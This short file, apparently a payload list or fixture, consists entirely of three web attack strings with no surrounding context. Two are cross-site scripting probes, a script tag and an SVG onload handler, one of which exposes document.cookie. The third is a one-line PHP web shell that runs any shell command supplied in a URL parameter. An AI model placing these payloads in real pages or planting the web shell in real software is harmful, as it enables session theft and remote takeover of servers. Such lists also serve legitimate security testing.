<script>alert('XSS-'+location.host)</script>
<svg/onload=alert(document.cookie)>
<?php system($_GET['cmd']); ?>
